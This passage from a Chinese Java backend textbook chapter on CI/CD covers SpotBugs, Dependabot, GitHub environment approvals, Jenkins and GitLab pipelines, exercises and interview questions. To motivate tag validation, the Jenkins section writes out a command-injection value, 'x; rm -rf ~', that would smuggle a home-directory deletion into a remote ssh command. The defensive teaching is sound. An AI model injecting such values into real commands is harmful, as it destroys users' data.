\[ERROR\] Failed to execute goal org.apache.maven.plugins:maven-checkstyle-plugin:3.6.0:check (checkstyle) on project minimall: You have 2 Checkstyle violations. -\> \[Help 1\]

Java 后端开发完整自学教材 · 第四卷 第 53 章 CI/CD 与 GitHub Actions

### 注意总耗时只有 5 秒：Checkstyle 在 validate 阶段失败，编译和测试都没有开始，这就是 53.2 节“便宜的 检查放在前面”的效果。

## 53.10.4 SpotBugs：在字节码里找缺陷 SHOULD KNOW

### SpotBugs 分析编译后的字节码，寻找空指针路径、资源未关闭、错误的相等比较等缺陷模式。配套工程第

### 一次接入 SpotBugs 时，它就找出了一个真实的设计问题，运行结果（节选，同一处还报告了构造器中的 EI\_EXPOSE\_REP2 ）：

\[ERROR\] Medium: com.example.minimall.dto.ErrorResponse.errors() may expose internal representation by returning ErrorResponse.errors \[...\] At ErrorResponse.java:\[line 6\] EI\_EXPOSE\_REP

### ErrorResponse 是一个 record，它的 errors 字段是 List 。record 只是浅不可变：字段不能重新赋值，但 调用者传进来的 ArrayList 仍可以在外部被修改，修改会反映到这个“不可变”的响应对象里。修复是在紧 凑构造器中做防御性复制，修复后 SpotBugs 不再报告：

**src/main/java/com/example/minimall/dto/ErrorResponse.java** **Java**

public record ErrorResponse(int status, String code, String message, String path, Instant timestamp, List\<FieldErrorItem\> errors) {

 public ErrorResponse { _// 防御性复制：record 只是“浅不可变”，List 字段需要自己保证不被外部修改_

 errors = errors == null ? List.of() : List.copyOf(errors); }

 public record FieldErrorItem(String field, String message) { } }

### SpotBugs 更有价值的地方，是拦下测试发现不了的缺陷。笔者在 PriceCalculator 中加入一个会员折扣常 量 new BigDecimal(0.95) ，并为它写了一个测试：300 元的商品满减后 280 元，乘以 0.95，期望 266.00。 测试通过，覆盖率门禁也通过，SpotBugs 却让构建失败了，运行结果（节选）：

\[INFO\] Tests run: 26, Failures: 0, Errors: 0, Skipped: 0 \[INFO\] All coverage checks have been met.

\[ERROR\] Medium: BigDecimal constructed from 0.95 in com.example.minimall.service. PriceCalculator.\<static initializer for PriceCalculator\>() \[...\] At PriceCalculator. java:\[line 17\] DMI\_BIGDECIMAL\_CONSTRUCTED\_FROM\_DOUBLE

\[ERROR\] Failed to execute goal com.github.spotbugs:spotbugs-maven-plugin:4.10.5.0:check (spotbugs) on project minimall: failed with 1 bugs and 0 errors -\> \[Help 1\]

### 为什么这是真正的缺陷？笔者用一个小程序验证，运行结果：

new BigDecimal(0.95) = 0.9499999999999999555910790149937383830547332763671875

0.10 x double rate = 0.09

0.10 x string rate = 0.10

0.95 无法用二进制浮点数精确表示， new BigDecimal(0.95) 忠实地保留了这个误差（第 6.7.3 节）。280 元时误差恰好被四舍五入掩盖，测试通过；0.10 元时，正确结果应是 0.095 四舍五入为 0.10，用了浮点构造 的折扣率却得到 0.09，少收了一分钱。全书“金额一律 BigDecimal ，且用字符串构造”的约定，就这样被机 器强制执行了。

Java 后端开发完整自学教材 · 第四卷 第 53 章 CI/CD 与 GitHub Actions

### 误报确实存在。最常见的是 Spring 应用中构造器注入的依赖、可变的 DTO 被报告为 EI\_EXPOSE\_REP2 。处理 原则是：先判断是不是真问题，是就修复；确认是误报，再写进 config/spotbugs/exclude.xml ，并在注释中 写明原因，而不是整体调低检查级别。

## 53.10.5 Dependabot：让依赖保持更新 SHOULD KNOW

依赖中的漏洞是后端最常见的安全风险之一，而手工追踪几十个依赖的新版本几乎不可能。**Dependabot** 是 GitHub 内置的依赖更新机器人：按配置的频率检查依赖，有新版本就自动创建一个升级 PR，这个 PR 和其 他 PR 一样要通过 CI 与评审才能合并。它还会根据 GitHub 的漏洞数据库，在依赖存在已知漏洞时发出安全 告警（Dependabot alerts），并可以自动创建修复漏洞的升级 PR（在仓库的 Code security 设置中开 启）。

**.github/dependabot.yml** **YAML**

_# Dependabot：每周检查一次依赖更新，为每个更新自动创建 PR（这些 PR 同样要通过 CI）_ version: 2

updates: - package-ecosystem: maven

 directory: / schedule:

 interval: weekly open-pull-requests-limit: 5

 groups: _# 质量门禁相关的插件放在同一个 PR 中升级_

 quality-tools: patterns:

 - "org.jacoco:\*" - "com.puppycrawl.tools:\*"

 - "com.github.spotbugs:\*" - "org.apache.maven.plugins:maven-checkstyle-plugin"

 ignore: _# 本书基线是 Spring Boot 3.5.x：升级到 4.x 需要专门的迁移计划（附录 D）_

 - dependency-name: "org.springframework.boot:spring-boot-starter-parent" update-types: \["version-update:semver-major"\]

 - dependency-name: "org.mybatis.spring.boot:\*" update-types: \["version-update:semver-major"\]

 - package-ecosystem: github-actions directory: /

 schedule: interval: weekly

 - package-ecosystem: docker directory: /

 schedule: interval: weekly

 ignore: _# 保持 JDK 21 基线，只接受 21 系列镜像的更新_

 - dependency-name: "eclipse-temurin" update-types: \["version-update:semver-major"\]

### 三个 package-ecosystem 分别负责 pom.xml 中的依赖与插件、工作流中 uses: 引用的 action、Dockerfile

中 FROM 的基础镜像。 groups 把相关的插件合并成一个 PR； ignore 跳过主版本升级：Spring Boot 4 与 MyBatis Spring Boot Starter 4 需要专门的迁移（附录 D），不应该以自动 PR 的形式混进日常合并。这个 文件不是工作流，actionlint 不检查它，笔者用 SchemaStore 发布的 Dependabot JSON Schema 校验通 过；故意把 interval 写成 every-week 时，校验器指出它必须是 daily 、 weekly 、 monthly 等取值之一。

Java 后端开发完整自学教材 · 第四卷 第 53 章 CI/CD 与 GitHub Actions

**通俗理解** **物业的定期巡检** 没有 Dependabot，就像住了五年从没检查过燃气管道，直到闻到味道才发现问题。Dependabot 是每 周上门的巡检员：发现某根管子（依赖）有了新型号就递给你一张更换单（PR），发现某根管子被通报 有隐患（漏洞）就加急提醒。换不换由你决定，但你至少知道了。回到技术上：它只负责发现与提议， 升级是否安全，仍然由 CI 的测试和人的评审判断。

**开发者思维** **门禁不是越多越好** 每加一道门禁，都会让一部分 PR 变红。如果规则是团队认可的、结果是准确的，变红就是在保护代 码；如果规则没有共识、误报很多，开发者很快学会用各种方式绕过它（加注解、调低级别、提交时跳 过检查），门禁就成了摆设，还降低了大家对 CI 的信任。所以：只引入能准确判断的规则；新门禁先以 “只报告不阻塞”的方式运行一段时间，清理掉存量问题后再改为阻塞；任何“暂时关闭门禁”的修 改，都应该像代码一样在 PR 中讨论。

### 53.11 环境与手动审批 ADVANCED

### 53.11.1 Environment：部署目标的“访问控制” ADVANCED

53.8 节的 `deploy.yml` 已经写了 `environment: name: ${{ inputs.environment }}` 。**Environment（环境）** 是 GitHub 中代表一个部署目标的对象，在 Settings → Environments 中创建。它提供三样东西：

1. **环境专属的 Secrets 与 Variables**：只有引用了这个环境的 job 才能读取， `staging` 的 job 拿不到 `production` 的密钥。
2. **部署保护规则（deployment protection rules）**：job 开始执行之前必须满足的条件。
3. **部署记录**：仓库主页的 Deployments 区域记录每个环境最近部署了哪次提交、由谁触发、运行页面的链 接。

### 53.11.2 保护规则：审批人、等待时间与部署分支 ADVANCED

以下内容依据 GitHub 官方文档：

- **Required reviewers（必需审核者）**：最多指定 6 个用户或团队，其中任意一人批准，job 才会继续； 可以勾选禁止自我审批，让触发部署的人不能批准自己的部署。
- **Wait timer（等待计时器）**：job 被触发后先等待指定的分钟数（1 到 43200）再执行，常用于“部署 staging 之后观察 30 分钟”。
- **Deployment branches and tags（部署分支与标签）**：限制哪些分支或标签可以部署到这个环境，例 如 `production` 只允许 `main` 。即使有人在 feature 分支上手动触发 `deploy.yml` 选了 production，job 也会被拒绝。

需要审批的 job 被触发后，运行页面显示等待审批，审批人会收到通知，点击 Review deployments 后选择 Approve and deploy 或 Reject，并可以留下说明。**在获得批准之前，job 拿不到环境的 Secrets**，所以未经 批准的运行无论如何也接触不到生产服务器的私钥。需要注意套餐限制：在 GitHub Free、Pro、Team 套餐 中，必需审核者与等待计时器只能用于公开仓库，私有仓库需要 GitHub Enterprise；Free 套餐的私有仓库 连环境 Secrets 都不可用，具体以官方文档为准。

Java 后端开发完整自学教材 · 第四卷 第 53 章 CI/CD 与 GitHub Actions

**最佳实践** **生产环境的推荐配置**

`production` 环境：必需审核者至少一人且禁止自我审批、部署分支只允许 `main` 、环境 Secrets 只放生

产服务器的凭据。 `staging` 环境：不设审批，允许自动部署，用来尽早发现问题。两个环境使用同一个 `deploy.yml` 、同一个镜像标签，区别只在环境的配置上，这样“在 staging 上验证过”才有意义。

### 53.11.3 从持续交付走向持续部署 ADVANCED

MiniMall 现在是持续交付：镜像自动产出，部署由人触发。向持续部署推进可以分两步：先让 main 构建成

功后**自动部署到 staging**，例如新增一个用 `on: workflow_run` 监听 `CI` 在 main 上成功完成的工作流，调用 同样的部署步骤；等测试、监控与自动回滚足够可靠，再让 production 也自动部署。每走一步，都先回答

53.1.4 节的三个问题：关键路径有测试吗？上线后能马上发现问题吗？出了问题能自动回滚吗？

### 53.12 其他 CI 工具：Jenkins 与 GitLab CI SHOULD KNOW

| **53.12.1 Jenkins 与 Jenkinsfile**  | **SHOULD KNOW** |  |
| --- | --- | --- |
| 置）： |  |  |
| `examples/other-ci/Jenkinsfile`**（节选）** |  | **Groovy** |

```
pipeline {
    agent any
    tools {
        maven 'maven-3.9'
        jdk 'jdk-21'    }
```

`     parameters { ` `         string(name: ` `'IMAGE_TAG'`, `defaultValue:` `''`, `description:` '要部署的镜像标签，留空则只构建不部署') }

```
    stages {
        stage('Build and Test') {
            steps {
                sh 'mvn -B verify'
            }
            post {
                always {
                    junit 'target/surefire-reports/*.xml'
                }            }
        }
        stage('Deploy') {
            when {
                beforeInput true
                allOf {
                    branch 'main'
```

 ` //  `_与_`  deploy.yml  `_相同的白名单：留空或含非法字符时不部署_ `                     expression { params.IMAGE_TAG ==~ /[A-Za-z0-9_][A-Za-z0-9._-]{0,127}/ ` } }

```
            }
```

Java 后端开发完整自学教材 · 第四卷 第 53 章 CI/CD 与 GitHub Actions

 input { message '部署到生产环境？'

 ok '部署' }

 steps { sshagent(credentials: \['deploy-ssh-key'\]) {

 sh 'ssh deploy@minimall.example.com "/opt/minimall/deploy.sh $IMAGE\_TAG"' }

 } }

 } }

对照 GitHub Actions 来读： agent 相当于 runs-on ， stage 相当于 job， post { always { ... } } 相当 于 if: always() ， junit 读取 surefire 的 XML 报告并展示测试趋势， input 相当于环境的必需审核者， sshagent 使用 Jenkins 凭据中心保存的私钥，相当于 Secrets。 when 中的 ==~ 是 Groovy 的整串正则匹 配，和 deploy.yml 的 Validate image tag 一样，让非法的标签根本进不了 ssh 命令：远程 Shell 会解析整 条命令字符串，参数 x; rm -rf ~ 会被拆成两条命令， deploy.sh 只能校验传给它的 x ，后面那条命令照样 执行。最大的不同在于运维：Jenkins 服务器、插件和构建节点都要自己安装、升级和加固。

## 53.12.2 GitLab CI SHOULD KNOW

### 公司使用 GitLab 托管代码时，CI 写在仓库根目录的 .gitlab-ci.yml 中，由 GitLab Runner 执行，概念与

### GitHub Actions 非常接近（下面的文件用 GitLab 官方的 CI JSON Schema 校验过语法，未在真实的 GitLab Runner 上运行）：

**examples/other-ci/.gitlab-ci.yml（节选）** **YAML**

stages: - test

default: image: maven:3.9-eclipse-temurin-21

 cache: key:

 files: - pom.xml

 paths: - .m2/repository

variables: MAVEN\_OPTS: "-Dmaven.repo.local=$CI\_PROJECT\_DIR/.m2/repository"

build: stage: test

 script: - mvn -B verify

 artifacts: when: always

 reports: junit: target/surefire-reports/TEST-\*.xml

integration-test: stage: test

 needs: \[build\] services:

 - name: mysql:8.4

Java 后端开发完整自学教材 · 第四卷 第 53 章 CI/CD 与 GitHub Actions `alias:` `mysql`

```
  variables:
    MYSQL_ROOT_PASSWORD: root
    MYSQL_DATABASE: minimall    MYSQL_USER: minimall
    MYSQL_PASSWORD: minimall123
    SPRING_DATASOURCE_URL: "jdbc:mysql://mysql:3306/minimall?serverTimezone=UTC"
    SPRING_DATASOURCE_USERNAME: minimall
    SPRING_DATASOURCE_PASSWORD: minimall123
  script:
    - mvn -B verify -Pintegration
```

GitLab 中每个顶层的键（除 `stages` 、 `default` 、 `variables` 、 `include` 、 `workflow` 这几个全局关键字外） 就是一个 job， `stage` 决定它属于哪个阶段， `needs` 声明依赖； `default` 中的 `image` 与 `cache` 对所有 job 生效（把它们直接写在顶层是旧写法，GitLab 官方文档已标为弃用）。job 默认运行在 `image` 指定的容器 中，所以 `services` 用别名 `mysql` 作为主机名，与 53.6.3 节容器 job 的写法相同；job 的 `variables` 也会 传给服务容器，MySQL 镜像据其中的 `MYSQL_*` 建库、建账号，作用相当于 GitHub Actions 中服务的 `env` 。缓存的 Maven 仓库必须位于项目目录内，所以用 `MAVEN_OPTS` 把本地仓库指到 `$CI_PROJECT_DIR/.m2/repository` 。

### 53.12.3 对比与选择 SHOULD KNOW

| **对比项** | **GitHub Actions** | **GitLab CI** | **Jenkins** |
| --- | --- | --- | --- |
| 配置文件 | `.github/workflows/*.yml` | `.gitlab-ci.yml` | `Jenkinsfile` （Groovy） |
| 运行环境 | GitHub 托管 runner 或自托管 | GitLab.com 共享 runner 或自托管 | 自己维护的服务器与节点 |
| 复用方式 | Action、可复用工作流 | `include` 、模板 | 插件、共享库 |
| 运维成本 | 低 | 低到中 | 高 |
| 典型用户 | 开源项目、使用 GitHub 的团队 | 使用 GitLab 的公司（含私有部署） | 内网环境复杂、历史悠久的企业 |

**开发者思维** **工具会变，流水线的思想不变** 三种工具的语法各不相同，但你在本章学到的东西都能直接迁移：阶段的划分与“失败即停止”、单元 测试与集成测试的分层、只读的默认权限与最小化的密钥、不可变的镜像标签、部署脚本加健康检查加 回滚、分支保护与必需检查。面试中被问到“用过 Jenkins 吗”，与其背诵语法，不如讲清楚你的流水 线为什么这样设计；入职后第一件事，是读懂团队现有的流水线文件，而不是急着换工具。

### 53.13 本章练习

### 一、概念题

**练习 53-1**　判断下面三个团队分别做到了持续集成、持续交付还是持续部署，并说明判断依据：(1) 每个 PR 自动运行测试，发布由运维每月手工打包上传；(2) 合并到 main 后自动构建镜像并部署到 staging，生产 发布需要产品负责人在页面上点击批准；(3) 合并到 main 后，通过全部检查的提交在 15 分钟内自动出现在 生产环境。

Java 后端开发完整自学教材 · 第四卷 第 53 章 CI/CD 与 GitHub Actions

**练习 53-2**　为什么流水线把 Checkstyle 放在最前面、把镜像构建放在测试之后？如果顺序反过来（先构建 并推送镜像，再运行测试），会带来什么问题？

**练习 53-3**　同一个工作流中， build job 执行了 mvn -B verify ，紧接着的 docker job 想直接使用 target/minimall.jar ，却提示文件不存在。解释原因，并给出至少两种解决办法。

**练习 53-4**　某个 job 只写了 permissions: packages: write ，在私有仓库中，它的第一步 actions/checkout 就失败了。为什么？应当怎样写？

**练习 53-5**　说明 secrets 、 vars 、 env 三者的区别，各举一个 MiniMall 中适合放进去的例子。

### 二、代码阅读题

**练习 53-6**　阅读下面的触发条件，判断 (a)–(e) 中哪些操作会触发这个工作流，并说明理由。

**YAML**

on: push:

 branches: \[main, 'release/\*\*'\] paths-ignore: \['docs/\*\*'\]

 pull\_request: branches: \[main\]

1. 推送到 feature/order-cancel ；(b) 从 feature/order-cancel 发起一个指向 main 的 PR；(c) 推送标签 v1.0.0 ；(d) 推送到 release/1.2 ，这次只修改了 docs/api.md ；(e) 推送到 main ，提交信息为 docs: fix typo \[skip ci\] 。

**练习 53-7**　写出下面的 metadata-action 配置在两种情况下生成的镜像标签：(1) 一个 PR 合并到 main， 合并提交为 4f2c9e1… ；(2) 推送标签 v2.1.0 ，它指向提交 8d3b7a0… 。

**YAML**

 flavor: latest=false tags: \|

 type=sha type=semver,pattern={{version}}

 type=semver,pattern={{major}} type=raw,value=latest,enable={{is\_default\_branch}}

**练习 53-8**　下面是最终版 ci.yml 中三个 job 的依赖关系（省略了具体步骤）。回答：(1) 某个 PR 的 build 失败时，另外两个 job 的状态是什么？(2) 如果把 Build and push image 设为 main 的必需检查，会 发生什么？

**YAML**

jobs: build:

 name: Build and test integration-test:

 name: Integration tests (MySQL) needs: build

 docker: name: Build and push image

 needs: \[build, integration-test\] if: github.event\_name == 'push'

Java 后端开发完整自学教材 · 第四卷 第 53 章 CI/CD 与 GitHub Actions

### 练习 53-9　一个仓库启用了 cache: maven ，并依次发生了三次运行：第一次是仓库的第一次运行；第二次 之前，开发者只修改了 ProductService.java ；第三次之前，开发者在 pom.xml 中升级了 JaCoCo 的版本。 分别说明三次运行开始时缓存是否命中、结束时是否保存新的缓存。

## 三、编程练习

### 练习 53-10　为 53.4 节的第一个工作流补充三项能力：(1) 同一分支或 PR 有新提交时，取消还在运行的旧 流水线；(2) job 最长运行 20 分钟；(3) 无论测试成败，都上传 target/surefire-reports/ ，保留 7 天。写 出完整的工作流，并用 actionlint 检查。

### 练习 53-11　团队计划明年把 JDK 升级到 25。编写一个工作流：在 PR 上同时用 JDK 21 和 JDK 25 构建， JDK 21 必须通过；JDK 25 失败只作为预警，不让整次运行失败。

### 练习 53-12　第 17 章约定发布时打附注标签 v1.2.0 。编写一个工作流：推送 v\*.\*.\* 标签时运行 mvn -B

### verify ，然后创建一个 GitHub Release，并把 target/minimall.jar 作为附件。

## 四、调试练习

### 练习 53-13　下面的工作流（ examples/broken/docker-job.yml 节选）推送后行为异常。阅读 actionlint 的

### 输出，找出全部错误并修复。

**YAML**

 docker: runs-on: ubuntu-latest

 needs: biuld permissions:

 contents: read package: write

 steps: - uses: actions/checkout@v4

 - uses: docker/login-action@v3 if: secrets.GHCR\_TOKEN != ''

 with: registry: ghcr.io

 username: ${{ github.actor }} password: ${{ secrets.GITHUB\_TOKEN }}

 - id: meta uses: docker/metadata-action@v5

 with: images: ghcr.io/${{ github.repository }}

 - uses: docker/build-push-action@v6 with:

 push: true tags: ${{ steps.metadata.outputs.tags }}

### 运行结果（行号对应完整文件；长行已折行，可选值列表已省略）：

examples/broken/docker-job.yml:17:3: job "docker" needs job "biuld" which does not exist in this workflow \[job-needs\]

examples/broken/docker-job.yml:22:7: unknown permission scope "package". all available permission scopes are "actions", ..., "packages", ... \[permissions\]

examples/broken/docker-job.yml:27:13: context "secrets" is not allowed here. available

Java 后端开发完整自学教材 · 第四卷 第 53 章 CI/CD 与 GitHub Actions

 contexts are "env", "github", "inputs", "job", "matrix", "needs", "runner", "steps", "strategy", "vars". see https://docs.github.com/en/actions/learn-github-actions/ contexts#context-availability for more details \[expression\]

examples/broken/docker-job.yml:41:21: property "metadata" is not defined in object type {meta: {conclusion: string; outcome: string; outputs: {annotations: string; ...; tags: string; version: string}}} \[expression\]

### 练习 53-14　两个测试类在开发者的 Windows 电脑上一直通过，在 CI 上却时好时坏。代码如下（三个类 在同一个测试包中）：

**Java**

| final class | FakeOrderStore { |
| --- | --- |
| static | final List\<String\> ORDERS = new ArrayList\<\>(); |
| private | FakeOrderStore() { |

 } }

class OrderCreateTest { @Test

 void createsOrder() { FakeOrderStore.ORDERS.add("20260315083000123000001");

 assertThat(FakeOrderStore.ORDERS).hasSize(1); }

}

class OrderListTest { @Test

 void listsCreatedOrders() { assertThat(FakeOrderStore.ORDERS).containsExactly("20260315083000123000001"); }

}

### 笔者用 mvn -B test -Dtest='Order\*Test' -Dsurefire.runOrder=reversealphabetical 重现了 CI 上的失败， 运行结果（节选）：

\[INFO\] Running com.example.minimall.order.OrderListTest \[ERROR\] Tests run: 1, Failures: 1, Errors: 0, Skipped: 0, Time elapsed: 0.145 s

 \<\<\< FAILURE! -- in com.example.minimall.order.OrderListTest Expecting actual:

 \[\] to contain exactly (and in same order):

 \["20260315083000123000001"\] \[INFO\] Running com.example.minimall.order.OrderCreateTest

\[INFO\] Tests run: 1, Failures: 0, Errors: 0, Skipped: 0, Time elapsed: 0.007 s -- in com.example.minimall.order.OrderCreateTest

### 说明失败的原因、为什么本地总是通过，以及正确的修复方式。

### 练习 53-15　开发者在 Windows 上新增了集成测试，注解写的是 @Sql("/sql/Products-IT.sql") ，

### src/test/resources/sql/ 中的文件名是 products-it.sql 。本地 mvn -B verify -Pintegration 通过，CI 的集成测试 job 报错（笔者临时移走脚本文件，连接本机 MySQL 执行 mvn clean test -Pintegration ，得 到了与 Linux 上相同的报错，节选）：

org.springframework.jdbc.datasource.init.CannotReadScriptException: Cannot read SQL script from class path resource \[sql/Products-IT.sql\]

Java 后端开发完整自学教材 · 第四卷 第 53 章 CI/CD 与 GitHub Actions `Caused by: java.io.FileNotFoundException: class path resource [sql/Products-IT.sql]`

```
  cannot be opened because it does not exist
```

解释为什么本地通过、CI 失败，给出修复与预防办法。另外，笔者第一次尝试重现时只移走了源文件、没有 执行 `clean` ，测试却仍然通过了，这又说明了什么？

**练习 53-16**　有人为了把构建日志保存成文件，把 CI 的构建步骤改成了下面这样。此后有一次 Checkstyle 违规，日志里明明打印了 `BUILD FAILURE` ，这个 step 却显示为绿色，有问题的代码被合并了。

**YAML**

```
      - name: Build and test
        run: mvn -B verify | tee build.log
```

笔者用 GitHub 在未指定 `shell` 时的执行方式 `bash -e` 运行同样的管道，Maven 输出 `BUILD FAILURE` 与 `You have 2 Checkstyle violations` ，而命令的退出码是 0。解释原因并修复。

### 五、实践任务

**练习 53-17**　在自己的 GitHub 账号下新建一个仓库，推送配套工程 `ch53-github-actions` 的内容，完成：

1. CI 运行通过，下载 `reports` Artifact 查看覆盖率报告；(2) 为 `main` 配置分支保护，必需检查为 `Build` `and test` 与 `Integration tests (MySQL)` ；(3) 新建分支，故意让 `PriceCalculatorTest` 的一个断言失败并 发起 PR，观察 PR 页面的状态，再修复它直到可以合并。记录每一步看到的界面与结论。 **练习 53-18**　把 actionlint 加入 CI：编写一个工作流，在每个修改了 `.github/workflows/` 下文件的 PR 上 下载 actionlint 1.7.12 并检查全部工作流。思考：这个工作流适合被设为必需检查吗？

### 53.14 迷你项目：为 MiniMall 配置完整的 CI/CD 流水线

### 需求

MiniMall 团队目前靠一位同事在自己的电脑上打包、手工上传服务器发布，最近一次发布把一处调试代码带 上了生产。你的任务是为 MiniMall 建立“提交即测试、合并即构建镜像推送 GHCR、手动一键部署”的完整 流水线，让“main 始终可发布”成为平台强制执行的规则。

### 功能清单

| **编号** | **功能** | **说明** |
| --- | --- | --- |
| F1 | 提交即测试 | push 到 main 与指向 main 的 PR 触发：Checkstyle、单元与切片测试、打包 |
| F2 | 覆盖率门禁 | JaCoCo 行覆盖率不低于 80%、分支覆盖率不低于 70%，报告作为 Artifact 上传 |
| F3 | 集成测试 | 使用 `services` 启动 MySQL 8.4，运行 `@Tag("integration")` 测试 |
| F4 | 静态检查与依赖更新 | SpotBugs 门禁；Dependabot 管理 Maven、GitHub Actions、Docker 三类依赖 |
| F5 | 镜像构建 | 只在合并到 main 或推送 `v*.*.*` 标签时构建镜像，推送到 GHCR，标签为提交 SHA 与语义化版本 |

Java 后端开发完整自学教材 · 第四卷 第 53 章 CI/CD 与 GitHub Actions

| **编号** | **功能** | **说明** |
| --- | --- | --- |
| F6 | 手动部署 | `workflow_dispatch` 选择环境与镜像标签，SSH 调用服务器上的部署脚本，健康检查失败自动回滚 |
| F7 | 保护与审批 | main 的分支保护与必需检查； `production` 环境需要审批 |

### 技术要求

- 使用 `actions/checkout@v4` 、 `actions/setup-java@v4` （Temurin 21， `cache: maven` ），工作流顶层权限 只读，只有 docker job 拥有 `packages: write` 。
- 每个 job 设置 `timeout-minutes` 和稳定的 `name` ；CI 工作流配置 `concurrency` 取消过时的运行，部署工 作流配置不取消的 `concurrency` 。
- 所有敏感信息放在 Environment Secrets 中，经 `env` 传入脚本；工作流中不出现任何明文密钥，也不直

接把外部输入拼进 `run` 。

- 所有工作流文件通过 actionlint 检查； `mvn -B verify` 与 `mvn -B verify -Pintegration` 在本地可以原样 执行。

### 实现步骤提示

1. 先在本地让 `mvn -B verify` 通过：引入 53.10 节的三个插件，按当前覆盖率设定阈值，清理 Checkstyle

与 SpotBugs 报告的存量问题。

2. 编写只有 `build` job 的 `ci.yml` ，推送后确认 Actions 页面出现运行记录、PR 上出现检查。
3. 给集成测试加上标签与 profile，增加 `integration-test` job，在本地用同样的三个环境变量验证一遍。
4. 增加 `docker` job，合并一次 PR，到仓库的 Packages 中确认镜像与标签；推送一个 `v0.1.0` 标签，确认

生成了 `0.1.0` 与 `0.1` 。

5. 在服务器（或第 50 章的 WSL2、虚拟机）上准备 `/opt/minimall/compose.yaml` 、 `.env` 与 `deploy.sh` ， 手工执行一次 `deploy.sh sha-xxxxxxx` 确认可用。
6. 创建 `staging` 与 `production` 环境并配置 Secrets 和审批，编写 `deploy.yml` ，先部署 staging，再部署

production。

7. 最后配置 main 的分支保护，并用一个故意失败的 PR 验证它确实拦得住。

### 验收标准

一个让测试失败的 PR 无法合并，PR 页面能直接跳转到失败的日志。

覆盖率低于阈值、出现 Checkstyle 违规或 SpotBugs 缺陷时， `Build and test` 失败。

合并到 main 后，GHCR 中出现 `sha-` 开头的新标签；PR 上不会构建镜像。

部署 production 时运行停在等待审批，批准后才执行；部署一个启动后健康检查失败的镜像时，服务自 动回滚到上一个版本。

能对照工作流文件，向别人讲清楚每个 job 做什么、为什么这样排列、密钥存在哪里。

### 扩展挑战

1. 在 PR 上也构建 Docker 镜像但不推送（ `push: false` ），让 Dockerfile 的错误在合并前暴露。

Java 后端开发完整自学教材 · 第四卷 第 53 章 CI/CD 与 GitHub Actions

2. 新增一个 `workflow_run` 工作流：CI 在 main 上成功后自动部署到 staging，实现 staging 的持续部署。
3. 用 `$GITHUB_STEP_SUMMARY` 把测试数量与覆盖率写进运行页面的摘要，评审者不用下载报告就能看到。
4. 把 `ci.yml` 中的四个 `docker/*` action 固定到完整的提交 SHA，并确认 Dependabot 仍然能为它们提交 升级 PR。

### 53.15 面试题

### 初级 Beginner

**Q1. CI 与 CD 有什么区别？持续交付与持续部署又有什么区别？**

**参考答案：** CI（持续集成）是频繁地把小批量修改合入主干，每次合入都自动构建并测试，几分钟内反馈结 果，解决的是“合进来的代码是否可靠”。CD 有两层含义：持续交付是每次通过流水线都自动产出可随时发 布的制品并部署到预发布环境，**上线由人决定**、一键完成；持续部署是通过流水线的提交**自动上线**，没有人工 审批。例如我们的 MiniMall：PR 上自动测试是 CI，合并后自动构建镜像、生产部署需要审批是持续交付。 **考察点：** 能否说清三者自动化到哪一步，能否结合项目举例，而不是只背英文全称。

**Q2. 你们项目的流水线包含哪些阶段？**

**参考答案：** 五个阶段，前一段失败后一段就不执行。Build：checkout、安装 JDK 21、Checkstyle 规范检 查、编译；Test：单元与切片测试、用服务容器 MySQL 跑集成测试、JaCoCo 覆盖率门禁；Package：打可 执行 JAR、构建 Docker 镜像；Scan：SpotBugs 静态分析、Dependabot 依赖更新；Deploy：手动触发， SSH 调用服务器脚本拉取镜像、重启并做健康检查，失败自动回滚。排序原则是越快越便宜的检查越靠前。 **考察点：** 是否真正搭过流水线；能否解释“失败即停止”和阶段顺序背后的理由。

**Q3. GitHub Actions 中 workflow、job、step、action 是什么关系？**

**参考答案：** workflow 是 `.github/workflows/` 下的一个 YAML 文件，由事件触发；一个 workflow 包含多个

job，job 默认并行，用 `needs` 串联，每个 job 在一台全新的 runner 上执行；一个 job 包含按顺序执行的 step，同一 job 的 step 共享文件系统；step 要么 `run` 一段 Shell 命令，要么 `uses` 一个 action，action 是 可复用的步骤，例如 `actions/checkout@v4` 。job 之间不共享文件，需要用 Artifact 传递。 **考察点：** 层次关系与“job 之间相互隔离”这个关键事实。

### 中级 Intermediate

**Q4. 如何保证主分支始终可发布？**

**参考答案：** 三层保障。流程上：Feature Branch 工作流，main 只能通过 PR 修改，PR 要小。自动化上：每

个 PR 自动运行规范检查、单元测试、集成测试和覆盖率、静态分析门禁，验证的是合并后的结果。平台规则 上：分支保护要求必需检查通过、至少一人批准、对话已解决、分支与 main 同步，禁止直接推送和强制推 送。另外，必需检查要选真正执行测试的 job，且这些工作流不能用路径过滤，否则会出现永远等待或被跳过 的检查。

**考察点：** 是否知道“CI 只报告，分支保护才执行”；是否了解必需检查的陷阱。

Java 后端开发完整自学教材 · 第四卷 第 53 章 CI/CD 与 GitHub Actions

**Q5. CI/CD 中的 Secrets 怎样管理？** **参考答案：** 敏感信息只放在 GitHub Secrets 中，绝不进仓库；按环境存放，staging 与 production 各一份 同名 Secret，生产 Secret 只有通过审批的部署 job 才能读取；在 step 中通过 `env` 传入脚本，不直接拼进 `run` ，不以任何形式打印； `GITHUB_TOKEN` 按 job 授予最小权限；SSH 部署密钥专用、可随时轮换，部署用户 权限最小；能用 OIDC 换取临时凭据的场景就不用长期密钥。还要知道 fork 的 PR 拿不到 Secrets，PR 阶段 的检查不应依赖它们。

**考察点：** 最小权限、作用域隔离、防泄露的意识，以及对 fork PR 安全模型的了解。

**Q6. CI 中怎样运行需要数据库的测试？** **参考答案：** 先用 JUnit 5 标签把集成测试和单元测试分开，单元测试每个 PR 都跑，集成测试放到单独的 job。数据库有两种提供方式：一是 `services` 启动 MySQL 容器，配健康检查，通过

`SPRING_DATASOURCE_URL` 等环境变量注入连接信息；二是 Testcontainers，测试代码自己启动容器，配合 `@ServiceConnection` 注入，GitHub 的 Ubuntu runner 自带 Docker。前者简单，后者与 CI 平台无关、本 地与 CI 一致。不建议用 H2 代替 MySQL 做集成测试，方言差异会让测试失去意义。

**考察点：** 测试分层，环境注入，健康检查，两种方式的取舍。

**Q7.** `GITHUB_TOKEN` **是什么？** `permissions` **应该怎么配置？** **参考答案：** 它是 GitHub 在每个 job 开始时自动签发的临时令牌，job 结束失效，权限只限于当前仓库。默 认权限取决于仓库设置，所以应在工作流中显式声明：顶层 `contents: read` ，需要写权限的 job 单独声明， 例如推送镜像的 job 加 `packages: write` 。要注意一旦写了 `permissions` ，没列出的权限都是 `none` ，job 级 配置会替换顶层配置，所以 job 中还要再写 `contents: read` 。

**考察点：** 最小权限原则与 `permissions` 的覆盖规则。

